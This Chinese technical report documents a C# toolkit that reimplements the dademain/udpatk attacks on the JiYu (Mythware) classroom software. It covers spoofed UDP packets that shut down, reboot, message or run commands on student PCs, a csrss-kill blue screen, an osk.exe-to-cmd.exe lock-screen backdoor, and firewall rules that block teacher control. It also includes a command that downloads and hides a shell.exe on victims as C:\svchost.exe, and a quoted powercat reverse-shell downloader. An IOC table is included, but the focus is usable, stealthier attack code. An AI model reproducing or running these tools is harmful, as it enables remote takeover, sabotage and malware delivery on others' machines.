# 10 · dademain 工具集落地报告（DademainTools.cs）

> 本报告对应实现文件：`src\JiYuKiller.Core\Attack\DademainTools.cs`（命名空间 `JiYuKiller.Core.Attack`）。
> 输入依据：`_analysis\04-dademain-re.md`、`_analysis\_readme_extracted.html`、udpatk.exe 提取物逆向（见 §4）。
> 构建验证：`dotnet build JiYuKiller.Core\JiYuKiller.Core.csproj -v q` → **0 错误 0 警告**（net10.0-windows）。

## 1. 概述

dademain.exe（"极域工具箱 v1.0.0.0"，作者 0dade）的攻击能力按其技术通道归为四类，本报告将四类工具集落地为四个自研模块：

| dademain 原功能组 | 自研实现 | 技术通道 |
|---|---|---|
| 重放攻击（关机/重启/蓝屏/伪造消息/发送命令） | `UdpAtk` | 极域 DMOC 模板重放，UDP 4705 |
| 系统后门（osk.exe → cmd.exe） | `OskBackdoor` | takeown/icacls 夺权 + 文件替换 |
| 防火墙脱控 / 恢复极域 | `FirewallTools` | netsh advfirewall |
| web 文件共享（miniweb.exe） | `MiniWeb` | HttpListener |

协议构造统一复用既有 `JiYuKiller.Core.Protocol.JiYuPacket`（DMOC 头、BuildPower/BuildRemoteRun/BuildMessage、SendUdp），不重复造轮子。

## 2. API 清单

```csharp
// A. 极域 UDP 打击集
public static class UdpAtk
{
    public const int  DefaultPort = 4705;
    public const int  MinExecIntervalMs = 20000;          // 发送命令通道 20 秒节流（dademain 说明书 FAQ[1]）
    public const string MsgShutdown = "教师将关闭您的计算机";   // udpatk 提取模板文案
    public const string MsgReboot   = "教师将重启您的计算机";
    public const string RemoteCmdPath = @"C:\Windows\system32\cmd.exe";
    public const string BlueScreenKillCsrss     = "taskkill /f /im csrss.exe";              // 蓝屏候选①（采用）
    public const string BlueScreenKillCsrssLoop = "for /l %a in (1,0,1) do taskkill /f /im csrss.exe"; // 蓝屏候选②（备选）

    public static void PowerOff   (string teacherIp, string studentIp, uint countdownSeconds = 15);
    public static void Reboot     (string teacherIp, string studentIp, uint countdownSeconds = 15);
    public static void FakeMessage(string teacherIp, string studentIp, string text);
    public static void ExecCmd    (string teacherIp, string studentIp, string cmdline);     // 无回显
    public static void BlueScreen (string teacherIp, string studentIp);
    // 批量版（逐 IP 循环 SendUdp）
    public static void PowerOffAll   (string teacherIp, IEnumerable<string> studentIps, uint countdownSeconds = 15);
    public static void RebootAll     (string teacherIp, IEnumerable<string> studentIps, uint countdownSeconds = 15);
    public static void FakeMessageAll(string teacherIp, IEnumerable<string> studentIps, string text);
    public static void ExecCmdAll    (string teacherIp, IEnumerable<string> studentIps, string cmdline);
    public static void BlueScreenAll (string teacherIp, IEnumerable<string> studentIps);
}

// B. 锁屏后门（osk.exe ↔ cmd.exe）
public static class OskBackdoor
{
    public const string OskFileName  = "osk.exe";
    public const string BackupSuffix = ".jyk.bak";
    public static bool IsAdmin();                       // WindowsPrincipal.IsInRole(Administrator)
    public static string ResolveOskDir();               // System32 / Sysnative / SysWOW64 三路解析
    public static (bool ok, string log) Install();      // 备份→takeown→icacls→删除→复制 cmd.exe
    public static (bool ok, string log) Restore();      // 删 osk.exe，.jyk.bak 移回
    public static bool IsInstalled();                   // 备份存在 或 osk.exe 与 cmd.exe 等大
}

// C. 防火墙脱控
public static class FirewallTools
{
    public const string RulePrefix      = "JYK-Block-";
    public const string RuleOut         = "JYK-Block-JiYu-Out";         // dir=out program=<StudentMain>
    public const string RuleInUdpRemote = "JYK-Block-JiYu-InUdpRemote"; // dir=in udp remoteport=7000-7010
    public const string RuleInUdpLocal  = "JYK-Block-JiYu-InUdpLocal";  // dir=in udp localport=7000-7010
    public const string JiYuInstallerRule = "StudentMain.exe";          // 极域自带放行规则名（udpatk 原法直接 set）
    public static string? FindStudentMain();             // Mythware / e-Learning Class 目录递归 2 层
    public static (bool ok, string log) Disconnect();
    public static (bool ok, string log) Restore();
}

// D. 内置 HTTP 文件服务器
public static class MiniWeb
{
    public static IDisposable Start(string rootDir, int port, out string url, Action<string>? log = null);
    // 仅 GET；文件流返回（ContentType 按扩展名）；目录列简单 HTML；
    // Path.GetFullPath 归一化 + rootDir 前缀校验，拒绝 ../；Dispose 即停止。
}
```

## 3. dademain 功能 → 自研实现对应表

| # | dademain 原功能 | 自研实现 | 差异说明 |
|---|---|---|---|
| 1 | 关机打击 | `UdpAtk.PowerOff` | 协议一致（DMOC 0x22A，cmdId 0x14\|0x10000000）。udpatk 提取模板倒计时为 15 秒（0x0F），我们默认同样 15 秒、可传 0 立即关机 |
| 2 | 重启打击 | `UdpAtk.Reboot` | 同上（cmdId 0x13\|0x10000000，文案"教师将重启您的计算机"） |
| 3 | 蓝屏打击 | `UdpAtk.BlueScreen` | **udpatk 无蓝屏专用 payload**（见 §4.5），改为经 ExecCmd 通道投递强杀 csrss 命令（bugcheck 0xF4）。详见表后说明 |
| 4 | 发送消息（伪造教师右下角消息） | `UdpAtk.FakeMessage` | 协议一致（DMOC 0x39E，category 0x800，cmdId 0x05，UTF-16 文本 @body+0x1C） |
| 5 | 发送命令（目标执行 cmd、无回显） | `UdpAtk.ExecCmd` | 协议一致（DMOC 0x36E，cmdId 0x0F，命令路径 cmd.exe + 参数区）。udpatk 的 -c 语义为整段命令（如 `-c "cmd.exe /c ipconfig"`），我们自动包装为 `/c <cmdline>`，效果相同 |
| 6 | 一键脱控（防火墙拦截极域） | `FirewallTools.Disconnect` | 原工具（udpatk -e break）只做 4 步：MpsSvc 自启+启动、启用防火墙、`set rule name="StudentMain.exe" new action=block`。我们保留这 4 步，另按任务要求新增 3 条 JYK-Block-* 规则（出站程序级 + 两条 UDP 7000-7010 入站），双保险 |
| 7 | 恢复极域 | `FirewallTools.Restore` | 原工具（udpatk -e continue）只 `set rule ... action=allow`；我们额外枚举并删除全部 JYK-Block-* 规则 |
| 8 | 关闭极域（杀 StudentMain.exe 进程） | 未实现 | 本任务范围外（四模块不含进程击杀）。可用 `UdpAtk.ExecCmd(..., "taskkill /f /im StudentMain.exe")` 间接达成 |
| 9 | 系统后门（osk.exe → cmd.exe，setup.bat） | `OskBackdoor.Install/Restore/IsInstalled` | setup.bat 把备份放"桌面"，我们放同目录 `osk.exe.jyk.bak`（更隐蔽）；流程一致（takeown → icacls → 覆盖） |
| 10 | web 文件共享（miniweb.exe，默认 8000） | `MiniWeb.Start` | miniweb.exe 为 2.6MB 独立程序（-d 目录，默认端口 8000）；我们用 HttpListener 实现同等语义（仅 GET 文件服务），端口由调用方传入 |
| 11 | 一键布控（hack.bat：miniweb + udpatk 投递木马） | 组合调用 | `MiniWeb.Start(shellDir, 8000)` + `UdpAtk.ExecCmd(teacherIp, victim, "cmd /c curl -o C:\\svchost.exe -O http://<本机IP>:8000/shell.exe && attrib +s +h C:\\svchost.exe && start C:\\svchost.exe")` |
| 12 | 生成被控 / 开启控制（msfvenom 生成 + meterpreter 接管） | 未实现 | 反弹 shell 生成/监听属另一任务域 |
| 13 | 原版程序（开启 udpAtk 并显示帮助） | 未实现（udpatk 已逆向，无需调用原程序） | §4.3 给出 udpatk 完整参数表 |
| 14 | System32 下管理员权限 cmd / 神秘小工具 ×2 | 未实现 | 任务范围外 |
| 15 | 极域小工具（SMB 取文件等） | 未实现 | udpatk -smbget 已逆向（§4.3），未落地 |

**蓝屏采用方案说明（#3）**：
- udpatk 解出镜像中**没有**蓝屏专用 payload hex：全镜像仅 4 个 DMOC 模板（msg/cmd/reboot/shutdown），且无 `csrss`、`taskkill`、`BSOD`、`bugcheck`、`NotMyFault`、`NtRaiseHardError`、`RtlAdjustPrivilege` 等任何蓝屏相关字符串（UTF-8/UTF-16 双扫描，§4.5）。
- Windows 系统目录没有"合法触发蓝屏"的自带命令（`cmd /c %windir%\system32\...` 路线不可行），powershell 触发蓝屏需要引入驱动或未文档化 API，均不可靠。
- 采用方案：`ExecCmd` 投递 **候选①** `taskkill /f /im csrss.exe`——csrss 为关键进程，强杀触发 bugcheck **0xF4 CRITICAL_OBJECT_TERMINATION** 蓝屏（Vista 及以后均有效）。前提是目标以管理员/系统权限执行命令，极域学生端通常以高权限运行，条件满足。
- **候选②** `for /l %a in (1,0,1) do taskkill /f /im csrss.exe` 为无限循环杀 csrss，针对一次 kill 未触发蓝屏的旧系统/加固环境兜底。切换方式：改 `BlueScreen`/`BlueScreenAll` 内使用的常量。

## 4. udpatk.exe 逆向结果

### 4.1 提取与解压

- `_analysis\` 下原有资源提取物中**没有** udpatk/miniweb 独立文件（res_extract 只解出空 RT_ICON 文件）；样本本体在 `_src\dademain_repo\dademain.exe`。
- 在已脱壳主镜像 `_analysis\_out_lzma_main.bin` 中定位两枚内嵌 UPX 工具：
  - **miniweb.exe**：文件偏移 `0x19C2C0`，大小 2,600,760 B（TOOLFILE_109，`-d` 目录，默认端口 8000）。
  - **udpatk.exe**：文件偏移 `0x4171F8`，大小 0xABA00 = 702,976 B（TOOLFILE_110），节区 UPX0/UPX1/.rsrc，PE 时间戳 0x6ad48e59。
- udpatk 壳参数：stub PEMAIN01(53 56 57 55) @0x67ED0，`lea rsi` 定位压缩流 @0x225，压缩长 0x67CA1，未压缩 **0x1E9A03** 字节。
- 解压关键坑：UPX 的 LZMA 流**没有 end-of-stream marker**，python `lzma.decompress`（一体式）报
  `LZMAError: Compressed data ended before the end-of-stream marker was reached`；
  必须用 `lzma.LZMADecompressor(format=FORMAT_RAW, filters=[{'id': FILTER_LZMA1, 'dict_size': 1<<24, 'lc':3, 'lp':0, 'pb':2}])`
  配合 `decompress(stream, max_length=0x1E9A03+0x10000)`，实际解出 0x1E9A00 字节（含 MZ/PE 字样，首字节为 x64 代码 `c3 0f 1f 40 00...`）。
  注：此坑对 dademain 主程序同样成立，`04-dademain-re.md` 附录配方如直接用 `lzma.decompress` 需按此修正。
- 临时产物 `_tmp_udpatk_unpacked.bin`（解出镜像）已删除；如需复现可重新执行上述解压。

### 4.2 四个 DMOC 模板（解出镜像内偏移）

udpatk 共内置 4 个 DMOC 模板，布局与 `JiYuPacket` 完全一致（`DMOC`+ver 0x00010000+bodyLen+GUID16）：

| 模板 | 镜像偏移 | bodyLen | 内容 |
|---|---|---|---|
| 发消息 (-msg) | 0x118000 | 0x39E | category 0x800，cmdId 0x05，文本插 @body+0x1C |
| 执行命令 (-c) | 0x1183C0 | 0x36E | cmdId 0x0F @body+0x18；命令路径 @body+0x20 = UTF-16 `C:\Windows\system32\cmd.exe`（pad 572）；参数区 @body+0x25C（pad 232）；showMode @body+0x344 |
| 重启 (-e r) | 0x118760 | 0x22A | cmdId 0x10000013 @body+0x18，倒计时 0x0F=15 秒 @body+0x1C，UTF-16 文案"教师将重启您的计算机" @body+0x28（镜像 0x1187A4） |
| 关机 (-e s) | 0x1189C0 | 0x22A | cmdId 0x10000014 @body+0x18，倒计时 0x0F=15 秒 @body+0x1C，UTF-16 文案"教师将关闭您的计算机" @body+0x28（镜像 0x118A04） |

发送目标：学生机 UDP **4705**（`-p P` 可改，默认值字符串 "4705" 在镜像 0x11DBDF）。

### 4.3 命令行参数（帮助文本区域 0x11D8AD 起）

```
usage: [-h] -ip IP [-p P] [-msg MSG] [-c C] [-l L] [-t T]
       [-smbget [<user>:<pass>@]<smb_path> <dst_path> [-hide] [-exe [exe_path args]]]
       [-e {r | s | g | nc | break | continue}]

  -ip IP      ip（支持单 IP / 段 "192.168.1.1-100" / CIDR "192.168.1.0/24"）
  -p P        port（默认 4705）
  -msg MSG    send_message      eg: -msg "HelloWord!"
  -c C        command           eg: -c "cmd.exe /c ipconfig"
  -l L / -t T 帮助文本为空描述，语义未完全逆向（疑为长度/超时参数，本次未落地）
  -e r        reboot（重启模板）
  -e s        shutdown（关机模板）
  -e g        本机学生端信息枚举（tasklist|find "Student"、netstat -ano|find、Student PID:）
  -e nc       powercat 反弹 shell：
              powershell IEX (New-Object System.Net.Webclient).DownloadString('https://xss.pt/hYvg');powercat -c <本机IP> -p <端口> -e cmd
  -e break    脱控：sc config MpsSvc start= auto；net start MpsSvc；
              netsh advfirewall set allprofiles state on；
              netsh advfirewall firewall set rule name="StudentMain.exe" new action=block
  -e continue 恢复：netsh advfirewall firewall set rule name="StudentMain.exe" new action=allow
  -smbget     SMB 取文件（net use /user:、copy /Y、attrib +s +h，-hide 隐藏、-exe 取完执行）
```

来源线索：帮助横幅 `https://github.com/ht0Ruial/Jiyu_udp_attack`。编译环境：MinGW-w64 GCC 15.2.0（msys2 ucrt64，`D:/cmd/msys2/...` 路径字符串）。本工具为 dademain 内置 udpatk 的原始出处工具。

### 4.4 与旧版 attackCore 的差异

NoTopDomain 仓库 `libs\attackCore.py` 为同族工具旧版源码：模板仅 3 个（msg/cmd/关机或重启合一），命令插入位置为整包绝对 index 578（body+550）；udpatk 新版升级为 4 个模板、命令参数区独立（body+0x25C 起）、增加 IP 段/CIDR、`-e` 子命令、`-smbget`。我们的 `JiYuPacket.BuildRemoteRun` 布局与**新版 udpatk 完全一致**（命令路径 pad 572 + 参数 pad 232 + showMode）。

### 4.5 蓝屏 payload 结论

**udpatk payload 未提取到蓝屏专用模板。** 证据：
- DMOC magic 全镜像仅 4 处（§4.2 四个模板），无第 5 个模板；
- 无 `蓝屏`（UTF-16）、`BSOD`、`bugcheck`、`csrss`、`taskkill`、`NotMyFault`、`NtRaiseHardError`、`RtlAdjustPrivilege` 字符串；
- dademain 说明书将"蓝屏打击"与"发送命令"并列为重放攻击项，推测原工具蓝屏即经命令通道投递实现（本报告 §3 采用相同思路）。

## 5. 模块实现要点与差异说明

### 5.1 UdpAtk
- 协议包全部复用 `JiYuPacket`（DMOC 头 + 0x22A/0x36E/0x39E 模板），与 udpatk 提取模板逐字段一致。
- 学生端不校验 UDP 源地址（只校验包内"教师IP"字段合法性），故 `teacherIp` 为伪造值。
- 发送命令无回显（dademain 说明书 FAQ[1]）；连续发送间隔 <20 秒可能失效——`MinExecIntervalMs` 常量提示批量调用方限速。

### 5.2 OskBackdoor
- `Install` 严格按任务要求：管理员检查（`WindowsPrincipal.IsInRole(WindowsBuiltInRole.Administrator)`）→ 备份 `osk.exe.jyk.bak`（不存在才备份）→ `takeown /f` + `icacls /grant *S-1-5-32-544:F`（用 SID 避免中文/英文系统组名差异）→ `File.Delete` → `File.Copy(cmd.exe → osk.exe)`。
- 路径解析（`ResolveOskDir`）处理三类环境：
  - 64 位 OS + 64 位进程 → `C:\Windows\System32`（锁屏实际启动的 64 位 osk.exe）；
  - 64 位 OS + 32 位进程（WOW64）→ `Sysnative` 别名直通真实 System32（避免文件重定向篡改路径），SysWOW64 作回退（`File.Exists` 双探测）；
  - 32 位 OS → `System32`（无 SysWOW64 目录）。
- `IsInstalled`：备份存在 **或** osk.exe 与 cmd.exe 等大（被覆盖特征；真实 osk.exe≈721KB、cmd.exe≈289KB，大小不会巧合相等）。
- `Restore`：删除被替换的 osk.exe，`.jyk.bak` 移回原名；与 setup.bat 相比备份位置从"桌面"改为同目录隐藏后缀（更隐蔽，也避免还原时找桌面的问题）。

### 5.3 FirewallTools
- `Disconnect` 双保险：udpatk 原法（MpsSvc 自启+启动、启用防火墙、极域自带规则 `StudentMain.exe` set block）+ 任务指定新增 3 条规则：
  - `JYK-Block-JiYu-Out`：dir=out，program=`<探测到的 StudentMain.exe>`，action=block；
  - `JYK-Block-JiYu-InUdpRemote`：dir=in，protocol=udp，remoteport=7000-7010，action=block；
  - `JYK-Block-JiYu-InUdpLocal`：dir=in，protocol=udp，localport=7000-7010，action=block。
  （"两条 UDP 7000-7010 入站规则"实现为 remoteport/localport 各一条，覆盖教师源端口与本机监听端口两种拦截口径。）
- `FindStudentMain`：`ProgramFiles`/`ProgramFilesX86` 下 `Mythware`、`e-Learning Class`（Mythware 国际版目录）递归 2 层搜索 `StudentMain.exe`。
- `Restore`：极域自带规则还原 allow；`netsh advfirewall firewall show rule name=all` 枚举后按前缀 `JYK-Block-` 删除全部本模块规则（兼容中英文系统 "规则名称:"/"Rule Name:"）。
- 注意：`net start MpsSvc` 在服务已启动时 exit≠0 属正常，已按非关键处理；未找到 StudentMain.exe 时返回 ok=false 并记录原因（部分拦截仍生效）。

### 5.4 MiniWeb
- `Start(rootDir, port, out url, log?)` → `IDisposable`；前缀 `http://+:port/`（管理员可直接监听；非管理员需先 `netsh http add urlacl` 授权，已在 XML 注释说明）。
- 仅接受 GET（其余 405）；文件按扩展名映射 ContentType 流式返回；目录请求返回简单 HTML 列表（HTML 实体转义）；`Path.GetFullPath` 归一化 + rootDir 前缀校验拒绝 `../`（403）；404 兜底。Dispose 停止监听并记录日志。
- 对应 dademain 一键布控里的 miniweb 角色（8000 端口托管 shell.exe）。

## 6. IOC 备注

| 类型 | 值 | 说明 |
|---|---|---|
| 样本哈希 | dademain.exe MD5 `EEFDA5519124F2F0BFDBD2D08C7D6875`，SHA256 `7A608E3316BED04F5F6753D0548E694E4DADA5C6ACC469896538E835EB2A78D5`（1,908,224 B） | 见 `04-dademain-re.md` |
| 内嵌工具 | miniweb.exe @0x19C2C0（2,600,760 B）、udpatk.exe @0x4171F8（702,976 B，UPX LZMA，未压缩 0x1E9A03） | 主镜像 `_analysis\_out_lzma_main.bin` |
| 工具出处 | github.com/ht0Ruial/Jiyu_udp_attack（udpatk 横幅） | MinGW GCC 15.2.0 编译 |
| 攻击者基础设施 | `https://xss.pt/hYvg`（powercat 下载器），powercat 反弹 `-p <端口> -e cmd` | udpatk -e nc 字符串 |
| 网络特征 | UDP 4705 重放（关机/重启/消息/命令）；防火墙规则名 `StudentMain.exe`（极域自带）/`JYK-Block-*`（本模块）；端口 7000-7010；HTTP 8000 托管、80 默认共享；4444 meterpreter | 规则名与端口可用于检测/清除 |
| 主机特征 | `C:\Windows\System32\osk.exe.jyk.bak` 备份存在 + osk.exe 与 cmd.exe 等大（后门态）；`C:\svchost.exe`（hack.bat 投递落点，attrib +s +h） | 本模块后门与 hack.bat 落点 |
| 行为特征 | 学生端收到 0x14/0x13/0x0F/0x05 DMOC 包即执行（无鉴权）；发送命令无回显、20 秒节流 | 检测：UDP 4705 DMOC 包源 IP≠真实教师机 |

## 7. 限制与注意事项

1. 发送命令通道 20 秒间隔限制（dademain 说明书 FAQ[1]），批量 ExecCmd/BlueScreen 建议按 `MinExecIntervalMs` 限速。
2. `BlueScreen` 依赖目标端高权限（学生端通常满足）；杀 csrss 触发的蓝屏码为 0xF4。
3. `OskBackdoor`/`FirewallTools` 需要管理员权限，相关方法内已做检查并返回 `(false, log)`。
4. `FirewallTools.Disconnect` 会启用 Windows 防火墙（udpatk 原法，否则 block 规则不生效），属可见副作用；`Restore` 只还原规则与极域放行，不关闭防火墙。
5. MiniWeb 非管理员监听需 URL ACL；仅实现 GET（miniweb.exe 原版亦为只读共享语义）。
6. 未落地项：杀 StudentMain 进程（可用 ExecCmd 间接实现）、msfvenom 生成/反弹 shell 监听、udpatk 的 -l/-t 参数语义（帮助文本为空描述，未逆向）、-smbget。
